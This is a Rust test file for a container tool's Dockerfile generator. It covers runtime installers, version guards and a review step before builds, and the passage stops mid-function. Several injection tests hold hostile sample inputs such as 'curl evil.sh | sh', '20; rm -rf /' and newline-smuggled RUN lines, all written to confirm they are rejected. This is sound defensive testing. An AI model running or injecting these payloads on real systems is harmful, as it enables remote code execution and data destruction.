use super::*;
use std::fs;

#[test]
fn generated_recipe_recognizes_editor_formatting_without_changing_bytes() -> Result<()> {
    let owner = tempfile::tempdir()?;
    let path = owner.path().join("renamed.Dockerfile");
    for prefix in ["\u{feff}", "# syntax=docker/dockerfile:1\r\n\t"] {
        let recipe = format!("{prefix}{GENERATED_RECIPE_MARKER}  \r\nFROM scratch\r\n");
        fs::write(&path, &recipe)?;
        assert_eq!(generated_recipe(&path)?, Some(recipe));
    }
    let padding = "#\n".repeat(512 * 1024);
    fs::write(&path, format!("{padding}{GENERATED_RECIPE_MARKER}\n"))?;
    assert!(generated_recipe(&path).is_err());
    Ok(())
}

#[test]
#[cfg(unix)]
fn generated_recipe_distinguishes_an_owned_directory_from_a_regular_recipe() -> Result<()> {
    let owner = tempfile::tempdir()?;
    let directory = owner.path().join("Dockerfile.omg");
    fs::create_dir(&directory)?;
    assert!(
        generated_recipe(&directory)?.is_none(),
        "an opened directory must not be classified as a generated recipe"
    );
    assert!(directory.is_dir());

    let regular = owner.path().join("regular.Dockerfile");
    let recipe = format!("{GENERATED_RECIPE_MARKER}\nFROM scratch\n");
    fs::write(&regular, &recipe)?;
    assert_eq!(generated_recipe(&regular)?, Some(recipe));
    Ok(())
}

#[cfg(unix)]
#[test]
fn generated_recipe_requires_unknown_review_even_with_generic_yes() {
    use std::os::unix::ffi::OsStrExt as _;
    use std::os::unix::fs::PermissionsExt as _;
    const NAME: &str =
        "core::container::tests::generated_recipe_requires_unknown_review_even_with_generic_yes";
    if crate::core::testing::run_isolated_test(NAME)
        || crate::config::Settings::rerun_test_unprivileged(NAME)
    {
        return;
    }
    if let Err(error) = nix::unistd::setsid()
        && error != nix::errno::Errno::EPERM
    {
        panic!("detach unattended generated-build fixture: {error}");
    }
    let owner = tempfile::tempdir().expect("private generated-build fixture");
    let project = owner.path().join("project");
    let bin = owner.path().join("bin");
    let config = owner.path().join("config");
    for path in [&project, &bin, &config] {
        fs::create_dir(path).expect("owned generated-build fixture directory");
    }
    let marker = owner.path().join("builder-started");
    let executable = bin.join("docker");
    fs::write(
        &executable,
        format!(
            "#!/bin/sh\nprintf '%s\\n' \"$@\" > '{}'\nprintf build > '{}'\n",
            owner.path().join("argv").display(),
            marker.display()
        ),
    )
    .expect("controlled container builder");
    fs::set_permissions(executable, fs::Permissions::from_mode(0o755))
        .expect("controlled builder executable");
    let manager = ContainerManager::with_runtime(ContainerRuntime::Docker);
    let generated = manager.generate_dockerfile("ubuntu:24.04", &[], &InstallerDigests::new());
    fs::write(project.join("Dockerfile.omg"), generated.content).expect("generated recipe");
    let previous = std::env::current_dir().expect("original fixture working directory");
    std::env::set_current_dir(&project).expect("private build context");
    temp_env::with_vars(
        [
            ("PATH", Some(bin.as_os_str())),
            ("OMG_CONFIG_DIR", Some(config.as_os_str())),
        ],
        || {
            assert_eq!(crate::core::paths::config_dir(), config);
            crate::core::privilege::set_yes_flag(true);
            let error = manager
                .build_with_options(
                    Path::new("Dockerfile.omg"),
                    "fixture:review",
                    &project,
                    false,
                    &[],
                    None,
                )
                .expect_err("generic yes cannot authorize unknown generated installs");
            assert!(format!("{error:#}").contains("attended controlling terminal"));
            assert!(
                !marker.exists(),
                "builder ran before explicit Unknown acceptance"
            );
            for (key, value, expected) in [
                (
                    std::ffi::OsStr::from_bytes(b"OMG_CONTAINER_ENV_\xff"),
                    std::ffi::OsStr::new("valid"),
                    "Generated build environment key is not UTF-8",
                ),
                (
                    std::ffi::OsStr::new("OMG_CONTAINER_ENV_VALUE"),
                    std::ffi::OsStr::from_bytes(b"invalid-\xff"),
                    "Generated build environment value is not UTF-8",
                ),
            ] {
                temp_env::with_var(key, Some(value), || {
                    let error = manager
                        .build_with_options(
                            Path::new("Dockerfile.omg"),
                            "fixture:review",
                            &project,
                            false,
                            &[],
                            None,
                        )
                        .expect_err("generated builds must reject non-UTF-8 environment data");
                    assert_eq!(error.to_string(), expected);
                    assert!(
                        !marker.exists(),
                        "invalid generated-build environment invoked its builder"
                    );
                });
            }
            for policy in [
                "banned_packages = ['glibc']\n",
                "require_pgp = true\n",
                "allowed_licenses = ['MIT']\n",
                "advisory_requirement = 'fresh_snapshot'\narch_advisory_repositories = ['core']\n",
                "advisory_requirement = 'optional'\n",
            ] {
                fs::write(config.join("policy.toml"), policy).expect("explicit container policy");
                let error = manager
                    .build_with_options(
                        Path::new("Dockerfile.omg"),
                        "fixture:review",
                        &project,
                        false,
                        &[],
                        None,
                    )
                    .expect_err("unresolved container packages cannot enforce an explicit policy");
                assert!(format!("{error:#}").contains("cannot enforce an explicit OMG policy"));
                assert!(
                    !marker.exists(),
                    "restricted generated build invoked its builder"
                );
            }
            fs::write(project.join("Dockerfile"), "FROM scratch\n").expect("user-supplied recipe");
            // Without OMG_TEST_MODE=1, custom Dockerfile must never invoke the PATH-hijacked
            // docker stub (High #5): either no root-controlled docker exists or real system docker runs.
            let _ = manager.build_with_options(
                Path::new("Dockerfile"),
                "fixture:custom",
                &project,
                false,
                &[],
                None,
            );
            assert!(!marker.exists());
            temp_env::with_var("OMG_TEST_MODE", Some("1"), || {
                manager
                    .build_with_options(
                        Path::new("Dockerfile"),
                        "fixture:custom",
                        &project,
                        false,
                        &[],
                        None,
                    )
                    .expect(
                        "custom Dockerfile retains its existing explicit-policy and builder contract",
                    );
            });
            assert!(marker.exists());
            assert_eq!(
                fs::read_to_string(owner.path().join("argv")).expect("custom builder argv"),
                format!(
                    "build\n-f\nDockerfile\n-t\nfixture:custom\n--\n{}\n",
                    project.display()
                )
            );
        },
    );
    std::env::set_current_dir(previous).expect("restore fixture working directory");
}

#[test]
#[cfg(unix)]
fn generated_recipe_terminal_binds_recipe_ignore_builder_and_policy() {
    use std::os::unix::fs::PermissionsExt as _;
    const NAME: &str =
        "core::container::tests::generated_recipe_terminal_binds_recipe_ignore_builder_and_policy";
    if crate::config::Settings::rerun_test_unprivileged(NAME) {
        return;
    }
    let Ok(case) = std::env::var("OMG_CONTAINER_BUILD_CASE") else {
        const DRIVER: &str = r#"
import importlib.util, os, sys, tempfile
from pathlib import Path
spec = importlib.util.spec_from_file_location('container_review_terminal', sys.argv[2])
terminal = importlib.util.module_from_spec(spec)
spec.loader.exec_module(terminal)
terminal.NAME = sys.argv[3]
for case in ('accept-docker', 'accept-podman', 'accept-empty', 'yes', 'recipe-change', 'ignore-change', 'builder-change', 'policy-change'):
    with tempfile.TemporaryDirectory(prefix='omg-container-case-') as folder:
        root = Path(folder)
        environment = dict(os.environ, OMG_CONTAINER_BUILD_CASE=case, OMG_CONTAINER_BUILD_ROOT=folder)
        def mutate():
            if case == 'recipe-change':
                with (root / 'project' / 'renamed.Dockerfile').open('a') as output:
                    output.write('\nRUN echo changed\n')
            elif case == 'ignore-change':
                (root / 'project' / 'renamed.Dockerfile.dockerignore').write_text('!secrets.key\n')
            elif case == 'builder-change':
                (root / 'bin' / 'docker').write_text('#!/bin/sh\nexit 19\n')
            elif case == 'policy-change':
                (root / 'config' / 'policy.toml').write_text("banned_packages = ['omg-generated-container']\n")
        code, transcript = terminal.terminal_case(Path(sys.argv[1]), 'generic-yes' if case == 'yes' else 'accept', environment,
            expected=(b'Coverage: unknown', b'omg-generated-container', b'Mutable image tags', b'coverage UNKNOWN'), before_answer=mutate)
        assert code == 0 and b'1 passed; 0 failed' in transcript, transcript.decode(errors='replace')
"#;
        let output = Command::new(
            crate::core::privilege::root_controlled_program_path("python3")
                .expect("existing terminal fixture Python"),
        )
        .args(["-c", DRIVER])
        .arg(std::env::current_exe().expect("current container test executable"))
        .arg(Path::new(env!("CARGO_MANIFEST_DIR")).join("scripts/test-arch-advisory-consent.py"))
        .arg(NAME)
        .output()
        .expect("bounded real controlling-PTY container review cases");
        let stdout = String::from_utf8_lossy(&output.stdout);
        let stderr = String::from_utf8_lossy(&output.stderr);
        assert!(output.status.success(), "{stdout}\n{stderr}");
        return;
    };
    let root = std::path::PathBuf::from(
        std::env::var_os("OMG_CONTAINER_BUILD_ROOT").expect("owned container fixture root"),
    );
    let project = root.join("project");
    let bin = root.join("bin");
    let config = root.join("config");
    for path in [&project, &bin, &config] {
        fs::create_dir(path).expect("owned build fixture directory");
    }
    let runtime = if case == "accept-podman" {
        ContainerRuntime::Podman
    } else {
        ContainerRuntime::Docker
    };
    let executable = bin.join(runtime.command());
    fs::write(
        &executable,
        r#"#!/bin/sh
set -eu
root=$OMG_CONTAINER_BUILD_ROOT
printf '%s\n' "$@" > "$root/argv"
recipe=''
ignore=''
while [ "$#" -gt 0 ]; do
 case "$1" in
  -f) recipe=$2; shift ;;
  --ignorefile) ignore=$2; shift ;;
 esac
 shift
done
[ -n "$ignore" ] || ignore="$recipe.dockerignore"
printf '%s' "$recipe" > "$root/recipe-path"
cat "$recipe" > "$root/seen-recipe"
cat "$ignore" > "$root/seen-ignore"
printf '%s' "${DOCKER_BUILDKIT-unset}" > "$root/buildkit"
printf build > "$root/builder-started"
"#,
    )
    .expect("controlled builder reads actual pinned recipe and ignore");
    fs::set_permissions(&executable, fs::Permissions::from_mode(0o755))
        .expect("controlled builder executable");
    let manager = ContainerManager::with_runtime(runtime);
    let recipe = manager
        .generate_dockerfile("ubuntu:24.04", &[], &InstallerDigests::new())
        .content;
    fs::write(project.join("renamed.Dockerfile"), &recipe).expect("renamed OMG recipe");
    if case != "accept-empty" {
        for (name, content) in [
            (".dockerignore", "root-rules\n"),
            (".containerignore", "podman-rules\n"),
            ("renamed.Dockerfile.dockerignore", "specific-rules\n"),
        ] {
            fs::write(project.join(name), content).expect("original ignore precedence fixture");
        }
    }
    let before = fs::read_dir(&project)
        .expect("original build context")
        .map(|entry| entry.expect("context entry").file_name())
        .collect::<std::collections::BTreeSet<_>>();
    let previous = std::env::current_dir().expect("original working directory");
    std::env::set_current_dir(&project).expect("private build context");
    let path = format!("{}:/usr/bin:/bin", bin.display());
    temp_env::with_vars(
        [
            ("PATH", Some(std::ffi::OsStr::new(&path))),
            ("OMG_CONFIG_DIR", Some(config.as_os_str())),
            ("DOCKER_BUILDKIT", None),
        ],
        || {
            let result = manager.build_with_options(
                Path::new("renamed.Dockerfile"),
                "fixture:review",
                &project,
                true,
                &["PINNED=value".into()],
                Some("builder"),
            );
            if case.starts_with("accept-") {
                result.expect("exact accepted Unknown build");
                assert_eq!(
                    fs::read_to_string(root.join("seen-recipe"))
                        .expect("builder received reviewed recipe"),
                    recipe
                );
                let ignore = if case == "accept-empty" {
                    ""
                } else if runtime == ContainerRuntime::Podman {
                    "podman-rules\n"
                } else {
                    "specific-rules\n"
                };
                assert_eq!(
                    fs::read_to_string(root.join("seen-ignore"))
                        .expect("builder received correct original ignore"),
                    ignore
                );
                let snapshot = std::path::PathBuf::from(
                    fs::read_to_string(root.join("recipe-path"))
                        .expect("actual private recipe path"),
                );
                assert!(!snapshot.starts_with(&project));
                assert!(
                    !snapshot.exists(),
                    "review namespace must retire after child exits"
                );
                assert_eq!(
                    fs::read_to_string(root.join("buildkit")).expect("actual builder mode"),
                    if runtime == ContainerRuntime::Docker {
                        "1"
                    } else {
                        "unset"
                    }
                );
                let argv = fs::read_to_string(root.join("argv")).expect("actual builder arguments");
                for expected in [
                    "fixture:review",
                    "--no-cache",
                    "PINNED=value",
                    "--target\nbuilder",
                ] {
                    assert!(argv.contains(expected));
                }
            } else {
                let error = result.expect_err("unaccepted or changed build must be refused");
                let message = format!("{error:#}");
                assert!(
                    message.contains(if case == "yes" {
                        "Security acknowledgement declined"
                    } else {
                        "changed"
                    }),
                    "{message}"
                );
                assert!(!root.join("builder-started").exists());
            }
        },
    );
    assert_eq!(
        before,
        fs::read_dir(&project)
            .expect("context after review")
            .map(|entry| entry.expect("context entry").file_name())
            .collect()
    );
    std::env::set_current_dir(previous).expect("restore working directory");
}

#[test]
fn dev_container_config_sanitizes_project_directory_name() {
    let config = dev_container_config(Path::new("/workspace/My Project!"));

    assert_eq!(config.name.as_deref(), Some("My-Project-dev"));
}

#[test]
fn test_container_config_default() {
    let config = ContainerConfig::default();
    assert_eq!(config.image, "ubuntu:24.04");
    assert!(config.rm);
    assert!(config.interactive);
}

#[test]
fn test_generate_dockerfile() {
    let manager = ContainerManager::with_runtime(ContainerRuntime::Docker);
    let dockerfile = manager
        .generate_dockerfile(
            "ubuntu:24.04",
            &[("node", "20.10.0")],
            &InstallerDigests::new(),
        )
        .content;
    assert!(dockerfile.contains("FROM ubuntu:24.04"));
    // Check for Node.js installation (new format installs runtimes)
    assert!(dockerfile.contains("Install Node.js") || dockerfile.contains("NODE_VERSION"));
}

#[test]
fn fedora_generation_ignores_namespaces_tags_and_digests() {
    let manager = ContainerManager::with_runtime(ContainerRuntime::Docker);
    let digest = "0".repeat(64);
    for image in [
        "fedora:44".to_owned(),
        "registry.example/research/fedora:44".to_owned(),
        "registry.example/ubuntu/fedora:44".to_owned(),
        format!("registry.example/research/fedora@sha256:{digest}"),
        "fedora:search".to_owned(),
        "registry.example/alpine/fedora:44".to_owned(),
    ] {
        let generated = manager.generate_dockerfile(
            &image,
            &[("python", "system"), ("node", "20"), ("java", "21")],
            &InstallerDigests::new(),
        );
        assert!(generated.runtime_errors.is_empty(), "{image}");
        assert!(generated.unpinned_urls.is_empty(), "{image}");
        for package in ["python3", "nodejs", "java-21-openjdk-devel"] {
            assert!(
                generated
                    .content
                    .contains(&format!("RUN dnf install -y {package} && dnf clean all")),
                "{image}: {}",
                generated.content
            );
        }
        assert!(!generated.content.contains("pacman"), "{image}");
        assert!(!generated.content.contains("apt-get"), "{image}");
        assert!(!generated.content.contains("apk add"), "{image}");
        assert_eq!(detect_container_shell(&image), "/bin/bash");
    }
}

#[test]
fn known_container_image_leaves_keep_their_native_providers() {
    let manager = ContainerManager::with_runtime(ContainerRuntime::Docker);
    for (image, command, shell) in [
        (
            "arm64v8/ubuntu:24.04",
            "apt-get install -y python3",
            "/bin/bash",
        ),
        (
            "registry.example/fedora/debian:bookworm",
            "apt-get install -y python3",
            "/bin/bash",
        ),
        (
            "archlinux:latest",
            "pacman -S --noconfirm python",
            "/bin/bash",
        ),
        (
            "archlinux/base:latest",
            "pacman -S --noconfirm python",
            "/bin/bash",
        ),
        (
            "registry.example/fedora/alpine:3.21",
            "apk add --no-cache python3",
            "/bin/sh",
        ),
        ("fedora-minimal:44", "dnf install -y python3", "/bin/bash"),
        ("centos:stream9", "dnf install -y python3", "/bin/bash"),
        (
            "opensuse/leap:15.6",
            "zypper install -y python3",
            "/bin/bash",
        ),
        (
            "opensuse/tumbleweed:latest",
            "zypper install -y python3",
            "/bin/bash",
        ),
    ] {
        let generated =
            manager.generate_dockerfile(image, &[("python", "system")], &InstallerDigests::new());
        assert!(generated.runtime_errors.is_empty(), "{image}");
        assert!(
            generated.content.contains(command),
            "{image}: {}",
            generated.content
        );
        assert_eq!(detect_container_shell(image), shell);
    }
    let image = "registry.example/fedora/custom:latest";
    let unknown = manager.generate_dockerfile(
        image,
        &[("python", "system"), ("go", "system"), ("node", "22")],
        &InstallerDigests::new(),
    );
    assert_eq!(
        unknown.runtime_errors,
        [
            format!("python: no system package installer for base image {image}"),
            format!("go: no system package installer for base image {image}"),
            format!("node: no system package installer for base image {image}"),
        ]
    );
    assert_eq!(unknown.content.matches("exit 1").count(), 3);
    assert!(!unknown.content.contains("process.versions.node"));
}

#[test]
fn fedora_development_image_installs_its_build_dependencies() {
    let manager = ContainerManager::with_runtime(ContainerRuntime::Docker);
    let generated = manager.generate_dockerfile("fedora:44", &[], &InstallerDigests::new());
    assert!(
        generated.content.contains(
            "RUN dnf install -y curl wget git gcc gcc-c++ make ca-certificates && dnf clean all"
        ),
        "{}",
        generated.content
    );
}

#[test]
fn unsupported_go_archive_provider_is_refused_before_download_selection() {
    let manager = ContainerManager::with_runtime(ContainerRuntime::Docker);
    for image in [
        "fedora:44",
        "archlinux:latest",
        "alpine:3.21",
        "registry.example/custom:latest",
    ] {
        let generated =
            manager.generate_dockerfile(image, &[("go", "1.23.5")], &InstallerDigests::new());
        assert!(!generated.runtime_errors.is_empty(), "{image}");
        assert!(generated.unpinned_urls.is_empty(), "{image}");
        assert!(
            generated
                .content
                .contains("OMG cannot satisfy runtime version request for go"),
            "{image}"
        );
        assert!(!generated.content.contains("https://go.dev/dl/"), "{image}");
    }
    let system =
        manager.generate_dockerfile("fedora:44", &[("go", "system")], &InstallerDigests::new());
    assert!(system.runtime_errors.is_empty());
    assert!(system.unpinned_urls.is_empty());
    assert!(
        system
            .content
            .contains("RUN dnf install -y golang && dnf clean all")
    );
    let debian = manager.generate_dockerfile(
        "debian:bookworm",
        &[("go", "1.23.5")],
        &InstallerDigests::new(),
    );
    assert!(debian.runtime_errors.is_empty());
    assert!(
        debian
            .unpinned_urls
            .iter()
            .any(|url| url.ends_with("go1.23.5.linux-amd64.tar.gz"))
    );
}

#[test]
fn python_distro_install_does_not_claim_the_requested_version_is_installed() {
    let manager = ContainerManager::with_runtime(ContainerRuntime::Docker);
    let generated = manager.generate_dockerfile(
        "ubuntu:24.04",
        &[("python", "3.13.2")],
        &InstallerDigests::new(),
    );

    assert!(
        !generated.content.contains("ENV PYTHON_VERSION="),
        "{}",
        generated.content
    );
    assert!(
        generated.content.contains("distribution default"),
        "{}",
        generated.content
    );
}

#[cfg(unix)]
#[test]
fn generated_python_version_check_rejects_a_different_distro_interpreter() -> Result<()> {
    use std::os::unix::fs::PermissionsExt;
    let manager = ContainerManager::with_runtime(ContainerRuntime::Docker);
    let generated = manager.generate_dockerfile(
        "ubuntu:24.04",
        &[("python", "3.13.2")],
        &InstallerDigests::new(),
    );
    let check = generated
        .content
        .lines()
        .find_map(|line| {
            line.strip_prefix("RUN ")
                .filter(|command| command.contains("OMG runtime version mismatch"))
        })
        .expect("generated Python installation must verify its request");
    let directory = tempfile::tempdir()?;
    let python = directory.path().join("python3");
    fs::write(&python, "#!/bin/sh\nprintf '3.12.9\\n'\n")?;
    fs::set_permissions(&python, fs::Permissions::from_mode(0o755))?;
    let output = std::process::Command::new("sh")
        .args(["-c", check])
        .env(
            "PATH",
            format!("{}:/usr/bin:/bin", directory.path().display()),
        )
        .output()?;

    assert!(!output.status.success(), "wrong Python provider must fail");
    assert!(String::from_utf8_lossy(&output.stderr).contains("OMG runtime version mismatch"));
    Ok(())
}

#[cfg(unix)]
#[test]
fn generated_python_version_check_accepts_matching_exact_and_partial_pins() -> Result<()> {
    use std::os::unix::fs::PermissionsExt;
    let manager = ContainerManager::with_runtime(ContainerRuntime::Docker);
    let directory = tempfile::tempdir()?;
    let python = directory.path().join("python3");
    fs::write(&python, "#!/bin/sh\nprintf '3.13.2\\n'\n")?;
    fs::set_permissions(&python, fs::Permissions::from_mode(0o755))?;
    for version in ["3.13.2", "3.13", "3"] {
        let generated = manager.generate_dockerfile(
            "ubuntu:24.04",
            &[("python", version)],
            &InstallerDigests::new(),
        );
        let check = generated
            .content
            .lines()
            .find_map(|line| {
                line.strip_prefix("RUN ")
                    .filter(|command| command.contains("OMG runtime version mismatch"))
            })
            .expect("generated installation must verify its request");
        let output = std::process::Command::new("sh")
            .args(["-c", check])
            .env(
                "PATH",
                format!("{}:/usr/bin:/bin", directory.path().display()),
            )
            .output()?;
        assert!(
            output.status.success(),
            "matching Python {version} must pass: {}",
            String::from_utf8_lossy(&output.stderr)
        );
    }
    Ok(())
}

#[test]
fn unsupported_runtime_constraints_make_direct_generated_builds_fail_closed() {
    let manager = ContainerManager::with_runtime(ContainerRuntime::Docker);
    let generated = manager.generate_dockerfile(
        "ubuntu:24.04",
        &[("python", ">=3.13")],
        &InstallerDigests::new(),
    );
    assert!(!generated.runtime_errors.is_empty());
    assert!(
        generated
            .content
            .contains("OMG cannot satisfy runtime version request for python")
    );
    assert!(!generated.content.contains("ENV PYTHON_VERSION="));
}

#[test]
fn container_request_node_prefix_selects_the_requested_provider() {
    let manager = ContainerManager::with_runtime(ContainerRuntime::Docker);
    let generated = manager.generate_dockerfile(
        "ubuntu:24.04",
        &[("node", "v22.13.1")],
        &InstallerDigests::new(),
    );
    assert!(generated.runtime_errors.is_empty());
    assert!(
        generated
            .content
            .contains("https://deb.nodesource.com/setup_22.x")
    );
    assert!(!generated.content.contains("setup_20.x"));
}

#[test]
fn container_review_unspecified_node_uses_a_nonempty_provider() {
    let manager = ContainerManager::with_runtime(ContainerRuntime::Docker);
    let generated =
        manager.generate_dockerfile("ubuntu:24.04", &[("node", "")], &InstallerDigests::new());
    assert!(generated.runtime_errors.is_empty());
    assert!(generated.content.contains("setup_20.x"));
    assert!(!generated.content.contains("setup_.x"));
}

#[cfg(unix)]
#[test]
fn container_review_version_guards_preserve_provider_failure() -> Result<()> {
    use std::os::unix::fs::PermissionsExt;
    let manager = ContainerManager::with_runtime(ContainerRuntime::Docker);
    let directory = tempfile::tempdir()?;
    for (runtime, version, output_text) in [
        ("go", "1.23.5", "go version go1.23.5 linux/amd64"),
        ("java", "21.0.5", "openjdk version \"21.0.5\""),
    ] {
        let executable = directory.path().join(runtime);
        let generated = manager.generate_dockerfile(
            "ubuntu:24.04",
            &[(runtime, version)],
            &InstallerDigests::new(),
        );
        assert!(generated.runtime_errors.is_empty());
        let check = generated
            .content
            .lines()
            .find_map(|line| {
                line.strip_prefix("RUN ")
                    .filter(|command| command.contains("OMG runtime version mismatch"))
            })
            .expect("runtime request must have a version guard");
        for provider_status in [17, 0] {
            fs::write(
                &executable,
                format!("#!/bin/sh\nprintf '%s\\n' '{output_text}'\nexit {provider_status}\n"),
            )?;
            fs::set_permissions(&executable, fs::Permissions::from_mode(0o755))?;
            let output = std::process::Command::new("sh")
                .args(["-c", check])
                .env(
                    "PATH",
                    format!("{}:/usr/bin:/bin", directory.path().display()),
                )
                .output()?;
            assert_eq!(
                output.status.success(),
                provider_status == 0,
                "{runtime} provider status {provider_status}"
            );
        }
    }
    Ok(())
}

#[cfg(unix)]
#[test]
fn container_review_go_archive_refuses_a_foreign_platform() -> Result<()> {
    use std::os::unix::fs::PermissionsExt;
    let manager = ContainerManager::with_runtime(ContainerRuntime::Docker);
    let generated = manager.generate_dockerfile(
        "arm64v8/ubuntu:24.04",
        &[("go", "")],
        &InstallerDigests::new(),
    );
    let guard = generated
        .content
        .find("dpkg --print-architecture")
        .expect("hardcoded amd64 archive must guard target architecture");
    let archive = generated
        .content
        .find("curl --proto '=https' --proto-redir '=https' --tlsv1.2 -fsSL -o /tmp/omg-go.tar.gz")
        .expect("archive install");
    assert!(guard < archive);
    assert!(generated.content.contains("amd64"));
    let check = generated
        .content
        .lines()
        .find_map(|line| {
            line.strip_prefix("RUN ")
                .filter(|command| command.contains("dpkg --print-architecture"))
        })
        .expect("platform guard");
    let directory = tempfile::tempdir()?;
    let dpkg = directory.path().join("dpkg");
    for (architecture, provider_status) in [("arm64", 0), ("amd64", 0), ("amd64", 17)] {
        fs::write(
            &dpkg,
            format!("#!/bin/sh\nprintf '%s\\n' '{architecture}'\nexit {provider_status}\n"),
        )?;
        fs::set_permissions(&dpkg, fs::Permissions::from_mode(0o755))?;
        let output = std::process::Command::new("sh")
            .args(["-c", check])
            .env(
                "PATH",
                format!("{}:/usr/bin:/bin", directory.path().display()),
            )
            .output()?;
        assert_eq!(
            output.status.success(),
            architecture == "amd64" && provider_status == 0,
            "{architecture}"
        );
    }
    Ok(())
}

#[test]
fn container_request_go_prefix_selects_a_valid_release_url() {
    let manager = ContainerManager::with_runtime(ContainerRuntime::Docker);
    let generated = manager.generate_dockerfile(
        "ubuntu:24.04",
        &[("go", "v1.23.5")],
        &InstallerDigests::new(),
    );
    assert!(generated.runtime_errors.is_empty());
    assert!(
        generated
            .content
            .contains("https://go.dev/dl/go1.23.5.linux-amd64.tar.gz")
    );
    assert!(!generated.content.contains("gov1.23.5"));
}

#[test]
fn container_request_java_system_uses_the_debian_jdk_provider() {
    let manager = ContainerManager::with_runtime(ContainerRuntime::Docker);
    let generated = manager.generate_dockerfile(
        "ubuntu:24.04",
        &[("java", "system")],
        &InstallerDigests::new(),
    );
    assert!(generated.runtime_errors.is_empty());
    assert!(generated.content.contains("apt-get install -y default-jdk"));
}

#[test]
fn container_request_rust_system_refuses_an_unsupported_provider() {
    let manager = ContainerManager::with_runtime(ContainerRuntime::Docker);
    let generated = manager.generate_dockerfile(
        "ubuntu:24.04",
        &[("rust", "system")],
        &InstallerDigests::new(),
    );
    assert!(!generated.runtime_errors.is_empty());
    assert!(!generated.content.contains("--default-toolchain system"));
}

#[test]
fn unresolved_runtime_aliases_are_refused_before_installer_generation() {
    let manager = ContainerManager::with_runtime(ContainerRuntime::Docker);
    for (runtime, version) in [
        ("node", "lts"),
        ("go", "latest"),
        ("bun", "latest"),
        ("bun", "system"),
        ("rust", "default"),
        ("go", "default"),
    ] {
        let generated = manager.generate_dockerfile(
            "ubuntu:24.04",
            &[(runtime, version)],
            &InstallerDigests::new(),
        );
        assert!(!generated.runtime_errors.is_empty(), "{runtime} {version}");
        assert!(generated.unpinned_urls.is_empty(), "{runtime} {version}");
        assert!(
            generated
                .content
                .contains("OMG cannot satisfy runtime version request")
        );
    }
}

#[cfg(unix)]
#[test]
fn failed_container_command_is_not_reported_as_an_empty_result() {
    let output = std::process::Command::new("sh")
        .args(["-c", "printf 'daemon unavailable' >&2; exit 17"])
        .output()
        .expect("run failure fixture");

    let error = require_successful_output(output, "Container listing")
        .expect_err("non-zero container command must fail");

    assert!(error.to_string().contains("status Some(17)"));
    assert!(error.to_string().contains("daemon unavailable"));
}

#[test]
fn non_debian_runtime_installs_use_the_base_image_package_manager() {
    let manager = ContainerManager::with_runtime(ContainerRuntime::Docker);
    let generated = manager.generate_dockerfile(
        "archlinux:latest",
        &[
            ("node", "22"),
            ("python", "3.12"),
            ("java", "21"),
            ("ruby", "3.3"),
        ],
        &InstallerDigests::new(),
    );
    assert!(generated.runtime_errors.is_empty(), "{generated:?}");
    let dockerfile = generated.content;

    assert!(!dockerfile.contains("apt-get"), "{dockerfile}");
    for package in ["nodejs", "python", "jdk-openjdk", "ruby"] {
        assert!(
            dockerfile.contains(&format!("pacman -S --noconfirm {package}")),
            "missing {package}: {dockerfile}"
        );
    }
}

#[test]
fn test_generate_dockerfile_generic() {
    let manager = ContainerManager::with_runtime(ContainerRuntime::Docker);
    // Test generic package installation (e.g. gcc)
    let dockerfile = manager
        .generate_dockerfile(
            "ubuntu:24.04",
            &[("gcc", "latest")],
            &InstallerDigests::new(),
        )
        .content;
    assert!(dockerfile.contains("apt-get install -y gcc"));

    let dockerfile_arch = manager
        .generate_dockerfile(
            "archlinux:latest",
            &[("vim", "latest")],
            &InstallerDigests::new(),
        )
        .content;
    assert!(dockerfile_arch.contains("pacman -S --noconfirm vim"));
}

#[test]
fn unsafe_base_image_normalizes_to_the_reported_fallback() {
    assert_eq!(
        normalized_base_image("ubuntu:24.04\nRUN evil"),
        "ubuntu:24.04"
    );
    assert_eq!(normalized_base_image("alpine:3.21"), "alpine:3.21");
}

#[test]
fn generate_dockerfile_never_emits_injected_base_image() {
    let manager = ContainerManager::with_runtime(ContainerRuntime::Docker);
    for evil in [
        "ubuntu:24.04 && RUN curl evil.sh | sh",
        "ubuntu\nRUN malicious",
        "$HOME",
        "-flag",
        "../../etc",
        "",
    ] {
        let dockerfile = manager
            .generate_dockerfile(evil, &[], &InstallerDigests::new())
            .content;
        assert!(
            dockerfile.starts_with("FROM ubuntu:24.04\n"),
            "base image {evil:?}"
        );
        assert!(!dockerfile.contains("evil"), "base image {evil:?}");
        assert!(!dockerfile.contains("malicious"), "base image {evil:?}");
    }
}

#[test]
fn generate_dockerfile_never_emits_injected_versions_or_runtime_names() {
    let manager = ContainerManager::with_runtime(ContainerRuntime::Docker);

    let dockerfile = manager
        .generate_dockerfile(
            "ubuntu:24.04",
            &[("node", "20; rm -rf /")],
            &InstallerDigests::new(),
        )
        .content;
    // Note: the legitimate cleanup line `rm -rf /var/lib/apt/lists/*`
    // exists in every Debian/Ubuntu Dockerfile, so assert on the
    // injected payload fragments instead.
    assert!(
        !dockerfile.contains("20;"),
        "version injection must be replaced"
    );
    assert!(
        !dockerfile.contains("NODE_VERSION=latest;"),
        "injected version must never survive"
    );

    let dockerfile = manager
        .generate_dockerfile(
            "ubuntu:24.04",
            &[("pkg; curl evil", "1.0")],
            &InstallerDigests::new(),
        )
        .content;
    assert!(
        !dockerfile.contains("curl evil") && !dockerfile.contains("install -y pkg;"),
        "runtime-name injection must be skipped entirely"
    );
}

#[test]
fn generate_dockerfile_accepts_valid_inputs_unchanged() {
    let manager = ContainerManager::with_runtime(ContainerRuntime::Docker);
    let dockerfile = manager
        .generate_dockerfile(
            "debian:bookworm-slim",
            &[("node", "20.10.0"), ("go", "1.22.5")],
            &InstallerDigests::new(),
        )
        .content;
    assert!(dockerfile.contains("FROM debian:bookworm-slim\n"));
    assert!(dockerfile.contains("NODE_VERSION=20"));
    assert!(dockerfile.contains("GO_VERSION=1.22.5"));
    assert!(!dockerfile.contains("curl -fsSL https://deb.nodesource.com"));
}

#[test]
fn default_go_release_uses_a_patch_version_and_verifies_its_digest() {
    let manager = ContainerManager::with_runtime(ContainerRuntime::Docker);
    let url = "https://go.dev/dl/go1.22.0.linux-amd64.tar.gz";
    let digests = InstallerDigests::from([(url.to_string(), "a".repeat(64))]);
    for version in ["", "1.22.0"] {
        let generated = manager.generate_dockerfile("ubuntu:24.04", &[("go", version)], &digests);
        assert!(generated.runtime_errors.is_empty(), "{generated:?}");
        assert!(generated.unpinned_urls.is_empty());
        assert!(generated.content.contains(url));
        assert!(generated.content.contains("ENV GO_VERSION=1.22.0\n"));
        assert!(generated.content.contains("sha256sum -c -"));
    }
}

#[test]
fn debian_runtime_packages_normalize_dotted_versions() {
